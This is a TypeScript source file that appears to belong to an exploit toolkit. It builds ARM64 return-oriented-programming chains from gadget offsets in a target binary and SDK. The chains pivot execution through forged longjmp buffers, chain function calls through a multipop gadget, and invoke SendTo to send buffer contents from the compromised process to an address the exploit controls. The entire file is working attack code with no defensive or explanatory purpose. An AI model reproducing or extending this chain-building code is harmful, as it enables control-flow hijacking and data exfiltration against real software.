// Shared ROP word-building blocks used by every datagram-B shape.
import { padTo, type Word, writeU64LE, zeros } from "./bytes.ts";
import { A_REGION_BYTES, FD_SLOT_OFF, JWAIT_OFF, OUTPUT_OFFSET, PC_SA_OFF, RESUME_CTX_BYTES } from "./constants.ts";
import {
  MAIN_G_BLR_X8,
  MAIN_G_BR_X6,
  MAIN_G_LDP_X0_X1,
  MAIN_G_LDR_X0_X19_38,
  MAIN_G_LDR_X8_SP8,
  MAIN_G_SIDEEFFECT_X8,
  MAIN_LONGJMP_PLT,
  SDK_MULTIPOP_VA,
  SDK_SENDTO_VA,
} from "../violet/index.ts";

/** fd_minus: the x19 value every chain continuation needs to reload fd via G_LDR_X0_X19_38. */
export function fdMinus(P: number): number {
  return P + FD_SLOT_OFF - 0x38;
}

/** Entered via longjmp(&JB): pc=main+G_ENTRY, sp=B_REGION. The 4-word G_ENTRY frame. */
export function bEntryHeader(sdk: number, fdMinusVal: number): number[] {
  return [sdk + SDK_MULTIPOP_VA, 0, 0, fdMinusVal];
}

/** 8-word longjmp(&jwaitAddr, 1) tail, entered with pc=G_LDP_X0_X1. */
export function bLongjmpTail(main: number, jwaitAddr: number): number[] {
  return [main + MAIN_G_LDP_X0_X1, main + MAIN_LONGJMP_PLT, jwaitAddr, 1, main + MAIN_G_BLR_X8, 0, 0, 0];
}

export interface SendtoLiteral {
  /** Only tail indices 20/21 are unread by the longjmp tail (above sp during SendTo). */
  readonly index: 20 | 21;
  readonly value: Word;
}

/**
 * 22-word SendTo(fd, bufAddr, length, 0, &pc_sa, 16) then longjmp(JWAIT).
 * `literal` optionally overwrites one of the two trailing words SendTo never
 * reads (the loader ack8 / barrier tag / pass-ack literal sent from there).
 */
export function fragSendtoWords(P: number, main: number, sdk: number, bufAddr: number, length: number, literal?: SendtoLiteral): Word[] {
  const words: Word[] = [
    0,
    bufAddr,
    length,
    0,
    P + PC_SA_OFF,
    16,
    sdk + SDK_SENDTO_VA,
    0,
    0,
    main + MAIN_G_LDR_X0_X19_38,
    main + MAIN_G_BR_X6,
    fdMinus(P),
    main + MAIN_G_LDR_X8_SP8,
    0,
    ...bLongjmpTail(main, P + JWAIT_OFF),
  ];
  if (words.length !== 22) throw new Error("internal: fragSendtoWords must be 22 words");
  if (literal) {
    words[literal.index] = literal.value;
  }
  return words;
}

/** SendTo(fd, P+OUTPUT_OFFSET, length, 0, &pc_sa, 16) then longjmp(JWAIT); no literal override. */
export function bSendtoTailWords(P: number, main: number, sdk: number, length: number): Word[] {
  return fragSendtoWords(P, main, sdk, P + OUTPUT_OFFSET, length);
}

/**
 * 14-word call triple: multipop(a0..a3,fn) -> G_BR_X6 -> fn -> G_LDR
 * trampoline (clobbers x0 with fd, harmless) -> next multipop (x19=fd_minus).
 * Equals the Milestone-A record call shape minus the stp result store.
 */
export function bCallWords(main: number, sdk: number, fdMinusVal: number, fn: number, a0: number, a1: number, a2: number, a3: number): number[] {
  return [
    a0,
    a1,
    a2,
    a3,
    0,
    0,
    fn,
    0,
    0,
    main + MAIN_G_BR_X6,
    main + MAIN_G_LDR_X0_X19_38,
    fdMinusVal,
    sdk + SDK_MULTIPOP_VA,
    fdMinusVal,
  ];
}

export function checkNoSideeffectWords(main: number, words: readonly Word[], what: string): void {
  if (words.includes(main + MAIN_G_SIDEEFFECT_X8)) {
    throw new Error(`${what} must not use main+0x1f5804`);
  }
}

/** A_PAD: `aPad` left-padded to A_REGION_BYTES with zeros (undefined means an all-zero pad). */
export function padAPad(aPad?: Uint8Array): Uint8Array {
  if (aPad === undefined) return zeros(A_REGION_BYTES);
  if (aPad.length > A_REGION_BYTES) {
    throw new RangeError(`A_PAD is ${aPad.length} B > ${A_REGION_BYTES} B`);
  }
  return padTo(aPad, A_REGION_BYTES);
}

/** 0xB0-byte longjmp jmp_buf: x19@0x00, x30(pc)@0x58, sp@0x68. */
export function packEnterJmpbuf(x19: number, pc: number, sp: number): Uint8Array {
  const buf = new Uint8Array(RESUME_CTX_BYTES);
  const view = new DataView(buf.buffer);
  writeU64LE(view, 0x00, x19);
  writeU64LE(view, 0x58, pc);
  writeU64LE(view, 0x68, sp);
  return buf;
}
